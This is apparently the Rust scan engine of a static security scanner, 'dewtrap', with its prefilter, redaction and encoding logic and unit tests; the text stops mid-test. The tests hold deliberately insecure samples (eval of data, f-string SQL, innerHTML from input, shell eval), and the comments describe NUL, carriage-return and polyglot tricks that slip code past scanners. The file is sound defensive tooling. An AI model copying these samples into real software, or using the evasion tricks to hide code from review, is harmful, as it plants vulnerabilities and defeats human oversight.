//! The scan engine: one `RegexSet` pass per file finds which rules can match at all, then only those
//! rules run line by line. Files are scanned in parallel with rayon.

use crate::flow::Flow;
use crate::rules::{RULES, Rule, Scope, Severity};
use crate::suppress::{self, Day};
use rayon::prelude::*;
use regex::{Regex, RegexSet, RegexSetBuilder};
use serde::Serialize;
use std::sync::OnceLock;

/// Files larger than this are skipped: generated bundles and data dumps, not hand-written code.
pub const MAX_FILE_BYTES: usize = 1 << 20;

/// Most findings one rule reports in one file. A generated or hostile file that repeats one
/// pattern on every line gave about 100,000 findings per MiB, all held in memory and printed.
/// The cap is per rule, not per file, so filling a file with one finding cannot hide another
/// rule's; a warning on stderr names the file and the rule.
/// shortcut: findings past the cap are not reported even when a baseline hides the first 1,000;
/// count after the baseline if a legacy file ever needs it.
pub const MAX_FINDINGS_PER_RULE: usize = 1000;

/// One rule match on one line. Serialized as is into the JSON report.
#[derive(Debug, Clone, Serialize)]
pub struct Finding {
    /// The rule's `FAMILY-NNN` ID.
    pub rule_id: &'static str,
    /// The rule's severity, after any `.dewtrap.toml` override.
    pub severity: Severity,
    /// Path as shown to the user: relative, `/`-separated.
    pub file: String,
    /// 1-based line number.
    pub line: usize,
    /// 1-based column of the match, in chars.
    pub column: usize,
    /// The rule's one-line title.
    pub message: &'static str,
    /// The trimmed line, cut to 160 chars; redacted for secret rules.
    pub snippet: String,
    /// The rule's fix advice.
    pub fix: &'static str,
    /// Stable ID for baselines; see [`fingerprint`].
    pub fingerprint: String,
    /// The commit that added the line, in `--history` mode only. Left out of JSON when absent.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub commit: Option<String>,
    /// The match inside `snippet` as (first char, char count), for the text report's caret.
    /// `None` when the snippet is redacted or the match lies past its end. Not serialized.
    #[serde(skip)]
    pub span: Option<(usize, usize)>,
    /// `dewtrap scan --fix` can rewrite this line; serialized only when true.
    #[serde(skip_serializing_if = "std::ops::Not::not")]
    pub fixable: bool,
}

/// A file to scan. `added` holds the 1-based line ranges a diff added; `None` means every line.
pub struct Source {
    /// Path as shown in findings: relative, `/`-separated.
    pub path: String,
    /// Decoded file content.
    pub text: String,
    /// Inclusive 1-based line ranges to report on; `None` reports on every line.
    pub added: Option<Vec<(usize, usize)>>,
}

/// Compiled rules plus the per-kind prefilter sets. Build one and share it across files.
pub struct Engine {
    set: OnceLock<Sets>,
    /// One smaller set per file kind, built on first use so a one-file hook run compiles only one.
    groups: Vec<(Vec<usize>, OnceLock<Sets>)>,
    patterns: Vec<Regex>,
    unless: Vec<Option<Regex>>,
    /// Per rule, the capture group named `pre`: a character the pattern needs before the code
    /// it reports (`(?P<pre>^|[^.\w])eval`), which is not part of the finding's position.
    pre: Vec<Option<usize>>,
    today: Day,
    require_reason: bool,
}

impl Engine {
    /// Compiles every rule's line pattern; the prefilter sets are built later, on first use.
    ///
    /// # Panics
    ///
    /// If a built-in pattern does not compile, which the unit tests rule out.
    pub fn new() -> Self {
        let groups = [
            "a.py",
            "a.js",
            ".github/workflows/a.yml",
            "a.c",
            "a.sh",
            "a.yaml",
            "a.txt",
        ]
        .iter()
        .map(|p| (applicable(p), OnceLock::new()))
        .collect();
        #[allow(clippy::expect_used, reason = "cannot fail: built-in patterns, tested")]
        let compile = |p: &str| Regex::new(&ascii_boundaries(p)).expect("built-in rules compile");
        let patterns: Vec<Regex> = RULES.iter().map(|r| compile(r.pattern)).collect();
        let pre = patterns
            .iter()
            .map(|p| p.capture_names().position(|n| n == Some("pre")))
            .collect();
        let unless = RULES.iter().map(|r| r.unless.map(compile)).collect();
        Self {
            set: OnceLock::new(),
            groups,
            patterns,
            unless,
            pre,
            today: suppress::today(),
            require_reason: false,
        }
    }

    /// Make suppressions without `reason="..."` silence nothing.
    #[must_use]
    pub fn require_reason(mut self, yes: bool) -> Self {
        self.require_reason = yes;
        self
    }

    /// Scans files in parallel; findings come back sorted by file, line and rule, so the output
    /// does not depend on thread scheduling.
    pub fn scan_all(&self, sources: &[Source]) -> Vec<Finding> {
        let mut findings: Vec<Finding> =
            sources.par_iter().flat_map_iter(|s| self.scan(s)).collect();
        sort(&mut findings);
        findings
    }

    /// Like [`Engine::scan_all`] for files that `load` reads (`None`: skipped), each one read,
    /// scanned and dropped by the same thread. Reading all of them first held the whole tree in
    /// memory.
    pub fn scan_loaded<T: Sync>(
        &self,
        files: &[T],
        load: impl Fn(&T) -> Option<Source> + Sync,
    ) -> Vec<Finding> {
        let scan = |f| load(f).map(|s| self.scan(&s)).unwrap_or_default();
        let mut findings: Vec<Finding> = files.par_iter().flat_map_iter(scan).collect();
        sort(&mut findings);
        findings
    }

    /// Scans one file, in line order.
    pub fn scan(&self, src: &Source) -> Vec<Finding> {
        let scope_path = scope_path(&src.path, &src.text);
        let ids = applicable(&scope_path);
        let possible = |text: &str| -> Vec<usize> {
            match self.groups.iter().find(|(g, _)| *g == ids) {
                Some((g, sets)) => matching(sets.get_or_init(|| build_sets(g)), text),
                None => {
                    let all = || build_sets(&(0..RULES.len()).collect::<Vec<_>>());
                    let mut found = matching(self.set.get_or_init(all), text);
                    found.retain(|i| ids.contains(i));
                    found
                }
            }
        };
        let mut candidates = possible(&src.text);
        let reader = Reader::of(&scope_path, &src.text);
        if let Some(reader) = &reader {
            candidates.extend(possible(&reader.whole_text(&src.text)));
            candidates.sort_unstable();
            candidates.dedup();
        }
        let mut flow = Flow::of(&scope_path, &src.text);
        let flow_rules = flow
            .as_ref()
            .map_or_else(Vec::new, |_| Flow::rules(&scope_path));
        // Rules that only a followed variable can bring in; they are not asked about plain lines.
        let plain_candidates = candidates.len();
        candidates.extend(flow_rules.iter().filter(|&i| ids.contains(i)));
        candidates[plain_candidates..].sort_unstable();
        let mut seen = std::collections::HashSet::new();
        candidates.retain(|i| seen.insert(*i));
        if candidates.is_empty() {
            return Vec::new();
        }
        // Lines and ranges both go up, so one cursor finds each line's range: searching every
        // range for every line took a minute on a diff with 200,000 hunks.
        let sorted;
        let added = match &src.added {
            Some(ranges) if ranges.is_sorted() => Some(ranges.as_slice()),
            Some(ranges) => {
                sorted = {
                    let mut v = ranges.clone();
                    v.sort_unstable();
                    v
                };
                Some(sorted.as_slice())
            }
            None => None,
        };
        let mut next = 0; // the first range that does not end before the current line
        // The whole-file part of an autofix guard, asked once per rule, not once per finding.
        let mut fix_allowed: Vec<(&str, bool)> = Vec::new();
        // Counted apart, so what a reader's view adds never uses up the cap of the plain lines.
        let mut counts = vec![[0; 3]; candidates.len()];
        let mut out = Vec::new();
        for (n, line) in src.text.lines().enumerate() {
            let line_no = n + 1;
            // Every line, also those a diff did not add: they say where a variable came from.
            let followed = flow.as_mut().and_then(|f| f.step(line));
            if let Some(added) = added {
                while added.get(next).is_some_and(|r| r.1 < line_no) {
                    next += 1;
                }
                if added.get(next).is_none_or(|r| r.0 > line_no) {
                    continue;
                }
            }
            let views = reader.as_ref().map_or_else(Vec::new, |r| r.views(line));
            for (c, &i) in candidates.iter().enumerate() {
                let rule = &RULES[i];
                // The line as it is, then what a reader's views of it add. Never instead: a call
                // can span U+2028 inside a string, and a comment in one part must not hide another.
                let plain = (c < plain_candidates).then(|| self.hit(i, line)).flatten();
                // Reported where the variable stands, in the line as it was written.
                let through = followed
                    .as_ref()
                    .filter(|_| plain.is_none() && flow_rules.contains(&i))
                    .filter(|(text, ..)| self.hit(i, text).is_some())
                    .map(|&(_, start, end)| {
                        (line, start, end, line[..start].chars().count() + 1, 2)
                    });
                let extra = views.iter().filter_map(|v| {
                    let known = plain.as_ref().is_some_and(|(start, _)| v.covers(*start));
                    let (start, end) = self.hit(i, &v.text).filter(|_| !known)?;
                    Some((&*v.text, start, end, v.column(start), 1))
                });
                let plain = plain.map(|(start, end)| {
                    let column = line[..start].chars().count() + 1;
                    (line, start, end, column, 0)
                });
                for (text, start, end, column, kind) in
                    plain.into_iter().chain(extra).chain(through)
                {
                    counts[c][kind] += 1;
                    if counts[c][kind] == MAX_FINDINGS_PER_RULE + 1 {
                        eprintln!(
                            "dewtrap: warning: {}: more than {MAX_FINDINGS_PER_RULE} {} findings; the rest are not reported",
                            crate::report::printable(&src.path),
                            rule.id
                        );
                    }
                    if counts[c][kind] > MAX_FINDINGS_PER_RULE {
                        continue;
                    }
                    let fix_allowed = match fix_allowed.iter().find(|(id, _)| *id == rule.id) {
                        Some(&(_, ok)) => ok,
                        None => {
                            let ok = crate::fix::file_allows(rule.id, &src.text);
                            fix_allowed.push((rule.id, ok));
                            ok
                        }
                    };
                    out.push(Finding {
                        rule_id: rule.id,
                        severity: rule.severity,
                        file: src.path.clone(),
                        line: line_no,
                        column,
                        message: rule.message,
                        snippet: snippet(rule, text, start),
                        fix: rule.fix,
                        fingerprint: fingerprint(rule.id, &src.path, text),
                        commit: None,
                        span: span(rule, text, start, end),
                        // A fix rewrites whole `\n` lines, so part of one is left to a person.
                        fixable: kind == 0
                            && fix_allowed
                            && crate::fix::rewrite(rule.id, text).is_some(),
                    });
                }
            }
        }
        redact_secret_lines(&mut out);
        out
    }

    /// Where rule `i` reports `line`, as byte offsets, unless the line excuses it.
    fn hit(&self, i: usize, line: &str) -> Option<(usize, usize)> {
        let (rule, pattern) = (&RULES[i], &self.patterns[i]);
        // The first match that is real, not only the first: a placeholder key must not hide a
        // live one after it, on a line that in minified code can be the whole file.
        let real = |m: &regex::Match<'_>| rule.validate.is_none_or(|v| v(m.as_str()));
        let m = pattern.find_iter(line).find(real)?;
        if self.unless[i].as_ref().is_some_and(|u| u.is_match(line))
            || suppress::suppressed(line, rule.id, self.today, self.require_reason)
        {
            return None;
        }
        // Where the reported code starts: after the `pre` group and any spaces, so the column, the
        // caret and the redaction all point at the same character.
        let start = self.pre[i]
            .and_then(|g| pattern.captures_at(line, m.start())?.get(g))
            .map_or(m.start(), |pre| pre.end());
        let code = &line[start..m.end()];
        Some((start + code.len() - code.trim_start().len(), m.end()))
    }
}

/// How the program that runs a file reads it, where that differs from its `\n` lines. Matched as
/// one line, `# dewtrap:ignore\reval(x)` silenced code that Python runs as a line of its own.
struct Reader {
    /// Besides `\n`, what ends a line: a bare `\r` (Python, YAML, old Mac files), and in
    /// JavaScript U+2028 and U+2029.
    line_ends: &'static [char],
    /// A shell drops NULs: `ev\0al "$x"` runs, and matched no rule.
    drops_nuls: bool,
}

/// Whether `line` holds one of `ends`. One search per character: a search for any of them decodes
/// every character of the file.
fn ends_in(line: &str, ends: &[char]) -> bool {
    ends.iter().any(|&c| line.contains(c))
}

/// A part of a line, or the line without its NULs, as a [`Reader`] sees it.
struct View<'a> {
    text: std::borrow::Cow<'a, str>,
    /// Byte offset in the line, and the number of characters before it.
    at: usize,
    before: usize,
    /// The line this is, when it only lost its NULs.
    with_nuls: Option<&'a str>,
}

impl Reader {
    /// `None` for almost every file: it holds nothing that is read in another way.
    fn of(scope_path: &str, text: &str) -> Option<Self> {
        let js = Scope::Js.applies(scope_path);
        let line_ends: &[char] = if js {
            &['\r', '\u{2028}', '\u{2029}']
        } else {
            &['\r']
        };
        let drops_nuls = Scope::Script.applies(scope_path) && text.contains('\0');
        let splits = text.lines().any(|line| ends_in(line, line_ends));
        (drops_nuls || splits).then_some(Self {
            line_ends,
            drops_nuls,
        })
    }

    /// The file for the prefilter, with `\n` for every line end so that `^` and `$` see them.
    fn whole_text(&self, text: &str) -> String {
        let mut text = text.replace(self.line_ends, "\n");
        if self.drops_nuls {
            text.retain(|c| c != '\0');
        }
        text
    }

    fn views<'a>(&self, line: &'a str) -> Vec<View<'a>> {
        let mut views = Vec::new();
        if ends_in(line, self.line_ends) {
            let (mut at, mut before) = (0, 0);
            for part in line.split_inclusive(self.line_ends) {
                views.push(View {
                    text: part.trim_end_matches(self.line_ends).into(),
                    at,
                    before,
                    with_nuls: None,
                });
                at += part.len();
                before += part.chars().count();
            }
        }
        if self.drops_nuls && line.contains('\0') {
            views.push(View {
                text: line.replace('\0', "").into(),
                at: 0,
                before: 0,
                with_nuls: Some(line),
            });
        }
        views
    }
}

impl View<'_> {
    /// Whether the plain line's finding at byte `start` already stands for this view.
    fn covers(&self, start: usize) -> bool {
        self.with_nuls.is_some() || (self.at..=self.at + self.text.len()).contains(&start)
    }

    /// 1-based column in the whole line of the view's byte `start`.
    fn column(&self, start: usize) -> usize {
        let chars = self.text[..start].chars().count();
        match self.with_nuls {
            None => self.before + chars + 1,
            Some(line) => {
                let mut kept = line.chars().enumerate().filter(|(_, c)| *c != '\0');
                kept.nth(chars).map_or(1, |(n, _)| n + 1)
            }
        }
    }
}

/// A line that holds a secret is redacted in every finding on it, not only in the secret rule's
/// own: `get(url, verify=False, headers={"Authorization": "Bearer ghp_..."})` is also a WEB-001
/// finding, and its snippet printed the token in every report. `findings` are in line order.
fn redact_secret_lines(findings: &mut [Finding]) {
    let secret = |f: &Finding| RULES.iter().any(|r| r.id == f.rule_id && r.is_secret());
    for line in findings.chunk_by_mut(|a, b| a.line == b.line) {
        // The shortest one: it stops before the first secret on the line.
        let redacted = line.iter().filter(|f| secret(f)).map(|f| &f.snippet);
        if let Some(redacted) = redacted.min_by_key(|s| s.len()).cloned() {
            for f in line {
                f.snippet.clone_from(&redacted);
                f.span = None;
            }
        }
    }
}

impl Default for Engine {
    fn default() -> Self {
        Self::new()
    }
}

/// The set runs over whole files, so `^`/`$` must mean line start/end, as they do per line.
/// Rule indices paired with one `RegexSet` over those rules.
type Sets = Vec<(Vec<usize>, RegexSet)>;

/// Patterns per `RegexSet`. One set over ~60 patterns outgrows the lazy DFA's cache and falls back
/// to a much slower engine (LangChain went from 0.3s to 1.9s), so each kind gets a few small sets.
const RULES_PER_SET: usize = 24;

fn build_sets(ids: &[usize]) -> Sets {
    ids.chunks(RULES_PER_SET)
        .map(|chunk| {
            #[allow(clippy::expect_used, reason = "cannot fail: built-in patterns, tested")]
            let set = RegexSetBuilder::new(chunk.iter().map(|&i| multiline(RULES[i].pattern)))
                .dfa_size_limit(64 << 20)
                .build()
                .expect("built-in rules compile");
            (chunk.to_vec(), set)
        })
        .collect()
}

/// Indices of the rules whose pattern occurs somewhere in `text`, ascending.
fn matching(sets: &Sets, text: &str) -> Vec<usize> {
    sets.iter()
        .flat_map(|(ids, set)| set.matches(text).into_iter().map(|j| ids[j]))
        .collect()
}

/// Indices of the rules whose scope covers `path`.
fn applicable(path: &str) -> Vec<usize> {
    (0..RULES.len())
        .filter(|&i| RULES[i].scope.applies(path))
        .collect()
}

/// The path whose name picks the rules: the file's own, or, for a script whose name has no
/// extension (`bin/deploy`, `.husky/pre-commit`), the name plus the extension its `#!` line
/// stands for. Without it such a script got only the rules for every file. An extension is only
/// ever added, so a `#!` line cannot take rules away.
fn scope_path<'a>(path: &'a str, text: &str) -> std::borrow::Cow<'a, str> {
    let name = path.rsplit('/').next().unwrap_or(path);
    let shebang = text.lines().next().and_then(|l| l.strip_prefix("#!"));
    let Some(shebang) = shebang.filter(|_| !name.contains('.')) else {
        return path.into();
    };
    // `#!/usr/bin/env -S python3 -u`, `#!/bin/bash -e`, `#! /usr/bin/python3.12`
    let mut words = shebang
        .split_whitespace()
        .map(|w| w.rsplit('/').next().unwrap_or(w));
    let interpreter = match words.next() {
        Some("env") => words.find(|w| !w.starts_with('-') && !w.contains('=')),
        other => other,
    };
    let interpreter = interpreter
        .unwrap_or_default()
        .trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
    let ext = match interpreter {
        "sh" | "bash" | "zsh" | "dash" | "ksh" | "ash" => "sh",
        "python" | "pypy" => "py",
        "node" | "nodejs" | "deno" | "bun" | "ts-node" | "tsx" => "js",
        _ => return path.into(),
    };
    format!("{path}.{ext}").into()
}

fn multiline(pattern: &str) -> String {
    format!("(?m:{})", ascii_boundaries(pattern))
}

/// Unicode `\b` keeps the regex crate off its fast DFA for any non-ASCII text; code identifiers
/// are ASCII, so an ASCII word boundary finds the same matches much faster.
fn ascii_boundaries(pattern: &str) -> String {
    pattern.replace(r"\b", r"(?-u:\b)")
}

/// Where the match `start..end` (byte offsets in `line`) sits in [`snippet`]'s trimmed text.
fn span(rule: &Rule, line: &str, start: usize, end: usize) -> Option<(usize, usize)> {
    if rule.is_secret() {
        return None;
    }
    let indent = line.len() - line.trim_start().len();
    let first = line[indent.min(start)..start].chars().count();
    let len = line[start..end].chars().count().max(1);
    (first < SNIPPET_CHARS).then(|| (first, len.min(SNIPPET_CHARS - first)))
}

/// The order of every report: by file, line and rule.
pub fn sort(findings: &mut [Finding]) {
    findings.sort_by(|a, b| (&a.file, a.line, a.rule_id).cmp(&(&b.file, b.line, b.rule_id)));
}

/// Longest snippet kept, in chars.
const SNIPPET_CHARS: usize = 160;

/// The trimmed line, cut to `SNIPPET_CHARS`. For a secret rule: at most `LOCATOR_CHARS` of the
/// text before the match at byte `start`, and nothing of the match or after it. Cutting by
/// position in the line instead printed the first 12 characters of a key that starts its line.
fn snippet(rule: &Rule, line: &str, start: usize) -> String {
    if rule.is_secret() {
        let before: String = line[..start]
            .trim_start()
            .chars()
            .take(LOCATOR_CHARS)
            .collect();
        return format!("{before}… (redacted)");
    }
    line.trim().chars().take(SNIPPET_CHARS).collect()
}

/// Longest part of a line shown before a redacted secret, in chars.
const LOCATOR_CHARS: usize = 12;

/// Stable across runs, versions and line moves: rule, path and the line's own text, whitespace collapsed.
pub fn fingerprint(rule_id: &str, path: &str, line: &str) -> String {
    let normalized: Vec<&str> = line.split_whitespace().collect();
    let mut h: u64 = 0xcbf2_9ce4_8422_2325; // FNV-1a 64
    for b in rule_id
        .bytes()
        .chain([0])
        .chain(path.bytes())
        .chain([0])
        .chain(normalized.join(" ").bytes())
    {
        h ^= u64::from(b);
        h = h.wrapping_mul(0x0100_0000_01b3);
    }
    format!("{h:016x}")
}

/// For each line, whether it holds a secret or is part of a private key: what must not be printed
/// from a file. Asked of the lines themselves, since a finding can be suppressed, in the baseline or
/// its rule disabled, and the lines of a key after the first have none.
pub(crate) fn secret_lines(lines: &[&str]) -> Vec<bool> {
    static PATTERNS: OnceLock<Vec<(&Rule, Regex)>> = OnceLock::new();
    let patterns = PATTERNS.get_or_init(|| {
        #[allow(clippy::expect_used, reason = "cannot fail: built-in patterns, tested")]
        let compile = |r: &Rule| Regex::new(&ascii_boundaries(r.pattern)).expect("rules compile");
        let secret = RULES.iter().filter(|r| r.is_secret());
        secret.map(|r| (r, compile(r))).collect()
    });
    let mut in_key = false;
    lines
        .iter()
        .map(|line| {
            in_key |= line.contains("-----BEGIN ") && line.contains("PRIVATE KEY");
            let hidden = in_key
                || patterns.iter().any(|(rule, p)| {
                    let real = |m: regex::Match<'_>| rule.validate.is_none_or(|v| v(m.as_str()));
                    p.find_iter(line).any(real)
                });
            in_key &= !line.contains("-----END ");
            hidden
        })
        .collect()
}

/// Reads a file for scanning; `None` for binary, oversized or unreadable files (the last two
/// with a warning on stderr).
pub fn load(path: &std::path::Path, display: String) -> Option<Source> {
    use std::io::Read;
    // Never read past the cap: a huge or sparse file would otherwise be loaded whole into memory.
    let mut bytes = Vec::new();
    if let Err(e) = std::fs::File::open(path)
        .and_then(|f| f.take(MAX_FILE_BYTES as u64 + 1).read_to_end(&mut bytes))
    {
        warn_not_scanned(&display, &e.to_string());
        return None;
    }
    if bytes.len() > MAX_FILE_BYTES {
        warn_not_scanned(&display, "larger than 1 MiB");
        return None;
    }
    from_bytes(display, &bytes, None)
}

/// A settings file of the scanned repo (config, ignore file): its bytes, if it is a regular file of
/// at most [`MAX_FILE_BYTES`]. `.dewtrap.toml` can be a link to `/dev/zero`, which has no end.
///
/// # Errors
///
/// The file is missing, unreadable, too large or not a regular file.
pub fn read_settings(path: &std::path::Path) -> std::io::Result<Vec<u8>> {
    use std::io::Read;
    check_settings(path)?;
    let mut bytes = Vec::new();
    std::fs::File::open(path)?
        .take(MAX_FILE_BYTES as u64 + 1)
        .read_to_end(&mut bytes)?;
    Ok(bytes)
}

/// The check behind [`read_settings`], for a file that other code reads.
///
/// # Errors
///
/// The file is missing, or (as `ErrorKind::Other`) too large or not a regular file.
pub fn check_settings(path: &std::path::Path) -> std::io::Result<()> {
    let meta = path.metadata()?;
    // A directory fails when it is read, at once.
    if !meta.is_file() && !meta.is_dir() {
        return Err(std::io::Error::other("not a regular file"));
    }
    if meta.len() > MAX_FILE_BYTES as u64 {
        return Err(std::io::Error::other("larger than 1 MiB"));
    }
    Ok(())
}

/// Says on stderr that a file was left out, so a skipped file never reads as a clean one.
/// Binary files are skipped by design and not reported.
pub fn warn_not_scanned(path: &str, why: &str) {
    eprintln!(
        "dewtrap: warning: not scanned: {}: {}",
        crate::report::printable(path),
        crate::report::printable(why)
    );
}

/// Decodes file bytes for scanning (UTF-8, UTF-8 with BOM, or UTF-16 with or without BOM,
/// lossily); `None` for oversized or binary content.
pub fn from_bytes(
    path: String,
    bytes: &[u8],
    added: Option<Vec<(usize, usize)>>,
) -> Option<Source> {
    if bytes.len() > MAX_FILE_BYTES {
        return None;
    }
    // Control characters in a comment do not stop a script from running, so a file whose name or
    // `#!` line promises code is scanned whatever its bytes look like. A binary magic number does
    // stop it. Asked before decoding: a tree can hold many images.
    let skip = || {
        let head = String::from_utf8_lossy(&bytes[..bytes.len().min(256)]);
        let code = applicable(&scope_path(&path, &head)) != applicable("a.txt");
        if code && has_binary_magic(bytes) {
            warn_not_scanned(&path, "a binary file with the name of a source file");
        }
        !code || has_binary_magic(bytes)
    };
    let text = match bytes {
        [0xff, 0xfe, rest @ ..] => utf16(rest, u16::from_le_bytes)?,
        [0xfe, 0xff, rest @ ..] => utf16(rest, u16::from_be_bytes)?,
        // UTF-16 without a BOM is half NULs: decode it. A long file looked binary and was skipped,
        // a short one was read as UTF-8 with a NUL between any two letters, where no rule matches.
        // shortcut: a shell also runs `\xff\xfe` or a comment of `a\0a\0` before an ASCII script,
        // which decodes to Chinese; scan the bytes as a second text if that is ever abused.
        _ => match utf16_without_bom(bytes) {
            Some(unit) => utf16(bytes, unit)?,
            None if is_binary(bytes) && skip() => return None,
            None => String::from_utf8_lossy(bytes.strip_prefix(b"\xef\xbb\xbf").unwrap_or(bytes))
                .into_owned(),
        },
    };
    Some(Source { path, text, added })
}

/// Decodes UTF-16 after its BOM, lossily; `None` if the decoded text still looks binary (UTF-32).
fn utf16(bytes: &[u8], unit: fn([u8; 2]) -> u16) -> Option<String> {
    let text: String = char::decode_utf16(bytes.chunks_exact(2).map(|p| unit([p[0], p[1]])))
        .map(|c| c.unwrap_or(char::REPLACEMENT_CHARACTER))
        .collect();
    (!is_binary(text.as_bytes())).then_some(text)
}

/// The byte order of UTF-16 text that has no BOM (what PowerShell 5's `>` and some Windows tools
/// write): in the first 8 KiB more than half of the code units have a NUL in one byte, and
/// almost none in the other. UTF-32 and NUL padding have NULs on both sides and stay binary.
/// shortcut: only text that is mostly Latin-1 is recognized; other scripts in BOM-less UTF-16
/// are still skipped as binary.
pub(crate) fn utf16_without_bom(bytes: &[u8]) -> Option<fn([u8; 2]) -> u16> {
    let sample = &bytes[..bytes.len().min(8192)];
    let units = sample.len() / 2;
    let nuls = |at: usize| sample.chunks_exact(2).filter(|p| p[at] == 0).count();
    let (first, second) = (nuls(0), nuls(1));
    if second * 2 > units && first * 16 <= units {
        Some(u16::from_le_bytes)
    } else if first * 2 > units && second * 16 <= units {
        Some(u16::from_be_bytes)
    } else {
        None
    }
}

/// Magic numbers that no source file can start with (each holds a control or non-UTF-8 byte), so
/// claiming one cannot hide a script. `GIF89a`, `%PDF-` and a bare `MZ` are printable and can open
/// a working polyglot script; those formats are left to the control-byte share in `is_binary`.
const BINARY_MAGIC: &[&[u8]] = &[
    b"\x7fELF",
    b"MZ\x90\0",         // PE
    b"\xfe\xed\xfa",     // Mach-O, big-endian
    b"\xce\xfa\xed\xfe", // Mach-O 32, little-endian
    b"\xcf\xfa\xed\xfe", // Mach-O 64, little-endian
    b"\xca\xfe\xba\xbe", // Mach-O fat, Java class
    b"\x89PNG\r\n\x1a\n",
    b"\xff\xd8\xff", // JPEG
    b"PK\x03\x04",   // ZIP, JAR, DOCX
    b"\x1f\x8b",     // gzip
    b"\0asm",        // wasm
    b"SQLite format 3\0",
];

/// A known magic number, or more than 1/16 of the first 8 KiB (and more than 64) are control bytes
/// other than \t \n \x0c \r and ESC. Compressed or random data has ~11% of those and text almost
/// none, so a stray NUL in a comment, even in a tiny file, no longer hides it. A file with the name
/// or `#!` line of a script is scanned whatever this says; see [`from_bytes`].
fn is_binary(bytes: &[u8]) -> bool {
    let sample = &bytes[..bytes.len().min(8192)];
    let control = sample
        .iter()
        .filter(|&&b| (b < 0x20 && !matches!(b, b'\t' | b'\n' | 0x0c | b'\r' | 0x1b)) || b == 0x7f)
        .count();
    control > 64.max(sample.len() / 16) || has_binary_magic(bytes)
}

fn has_binary_magic(bytes: &[u8]) -> bool {
    BINARY_MAGIC.iter().any(|m| bytes.starts_with(m))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn src(path: &str, text: &str) -> Source {
        Source {
            path: path.into(),
            text: text.into(),
            added: None,
        }
    }

    #[test]
    fn per_kind_sets_find_the_same_as_the_full_set() {
        let text: String = RULES
            .iter()
            .flat_map(|r| r.bad.iter())
            .map(|b| format!("{b}\n"))
            .collect();
        let fast = Engine::new();
        let mut slow = Engine::new();
        slow.groups.clear();
        for path in [
            "x.py",
            "x.ts",
            ".github/workflows/ci.yml",
            "x.c",
            "Dockerfile",
            "k8s.yaml",
            "README.md",
        ] {
            let ids = |e: &Engine| {
                e.scan(&src(path, &text))
                    .iter()
                    .map(|f| (f.line, f.rule_id))
                    .collect::<Vec<_>>()
            };
            let found = ids(&fast);
            assert!(!found.is_empty(), "{path}");
            assert_eq!(found, ids(&slow), "{path}");
        }
    }

    #[test]
    fn finds_rule_with_line_and_column() {
        let f = Engine::new().scan(&src("app.py", "x = 1\n  cur.execute(f\"SELECT {a}\")\n"));
        assert_eq!(f.len(), 1);
        assert_eq!((f[0].rule_id, f[0].line, f[0].column), ("INJ-001", 2, 6));
    }

    #[test]
    fn a_script_without_an_extension_gets_the_rules_of_its_shebang() {
        let e = Engine::new();
        let ids = |path: &str, text: &str| {
            let found = e.scan(&src(path, text));
            found
                .iter()
                .map(|f| (f.line, f.rule_id))
                .collect::<Vec<_>>()
        };
        for shebang in [
            "#!/bin/sh",
            "#!/bin/bash -e",
            "#! /usr/bin/env bash",
            "#!/usr/bin/env -S bash -eu",
        ] {
            let text = format!("{shebang}\neval \"$cmd\"\n");
            assert_eq!(ids("bin/deploy", &text), [(2, "INJ-020")], "{shebang}");
            assert_eq!(
                ids(".husky/pre-commit", &text),
                [(2, "INJ-020")],
                "{shebang}"
            );
        }
        for shebang in [
            "#!/usr/bin/python3",
            "#!/usr/bin/env python3.12",
            "#!/usr/bin/env -S PYTHONPATH=. python -u",
        ] {
            let text = format!("{shebang}\nresult = eval(data)\n");
            assert_eq!(ids("tools/migrate", &text), [(2, "INJ-005")], "{shebang}");
        }
        let node = "#!/usr/bin/env node\nel.innerHTML = userInput;\n";
        assert_eq!(ids("cli", node), [(2, "INJ-009")]);
        // An extension, an unknown interpreter or a `#!` below the first line changes nothing.
        let py = "#!/usr/bin/python3\nresult = eval(data)\n";
        assert_eq!(ids("notes.txt", py), []);
        assert_eq!(ids("tool", &py.replace("python3", "perl")), []);
        assert_eq!(ids("tool", &format!("\n{py}")), []);
        // A shebang only adds rules: a Dockerfile that claims to be Python keeps its own.
        let docker = "#!/usr/bin/python3\nFROM node:latest\n";
        assert_eq!(
            ids("Dockerfile", docker),
            ids("Dockerfile", &docker[19..])
                .iter()
                .map(|&(l, id)| (l + 1, id))
                .collect::<Vec<_>>()
        );
        assert!(!ids("Dockerfile", docker).is_empty());
    }

    #[test]
    fn scope_limits_rules_to_their_languages() {
        assert!(
            Engine::new()
                .scan(&src("notes.md", "cur.execute(f\"SELECT {a}\")"))
                .is_empty()
        );
    }

    #[test]
    fn added_lines_only_in_diff_mode() {
        let mut s = src("a.py", "eval(x)\neval(y)\n");
        s.added = Some(vec![(2, 2)]);
        let f = Engine::new().scan(&s);
        assert_eq!(f.iter().map(|f| f.line).collect::<Vec<_>>(), vec![2]);
    }

    #[test]
    fn added_ranges_in_any_order_or_overlapping_select_the_same_lines() {
        let text = "eval(a)\n".repeat(12);
        let lines = |added: Vec<(usize, usize)>| {
            let mut s = src("a.py", &text);
            s.added = Some(added);
            let found = Engine::new().scan(&s);
            found.iter().map(|f| f.line).collect::<Vec<_>>()
        };
        assert_eq!(lines(vec![(2, 3), (7, 7), (11, 40)]), [2, 3, 7, 11, 12]);
        assert_eq!(lines(vec![(11, 40), (7, 7), (2, 3)]), [2, 3, 7, 11, 12]);
        assert_eq!(
            lines(vec![(1, 9), (2, 3), (5, 4)]),
            (1..=9).collect::<Vec<_>>()
        );
        assert_eq!(lines(vec![(1, 2), (1, 5), (9, 8)]), [1, 2, 3, 4, 5]);
        assert_eq!(lines(vec![]), Vec::<usize>::new());
    }

    #[test]
    fn inline_suppression() {
        let e = Engine::new();
        assert!(
            e.scan(&src(
                "a.py",
                "eval(x)  # dewtrap:ignore INJ-005 trusted input"
            ))
            .is_empty()
        );
        assert!(e.scan(&src("a.py", "eval(x)  # dewtrap:ignore")).is_empty());
        assert_eq!(
            e.scan(&src("a.py", "eval(x)  # dewtrap:ignore SEC-001"))
                .len(),
            1
        );
        let expired = "eval(x)  # dewtrap:ignore INJ-005 expires=2000-01-01";
        assert_eq!(e.scan(&src("a.py", expired)).len(), 1);
        let unexplained = "eval(x)  # dewtrap:ignore INJ-005";
        assert_eq!(
            e.require_reason(true).scan(&src("a.py", unexplained)).len(),
            1
        );
    }

    #[test]
    fn secrets_are_redacted() {
        let line = concat!("key = \"AKIA", "Q3XB4ZC7RT2MLW9P\"");
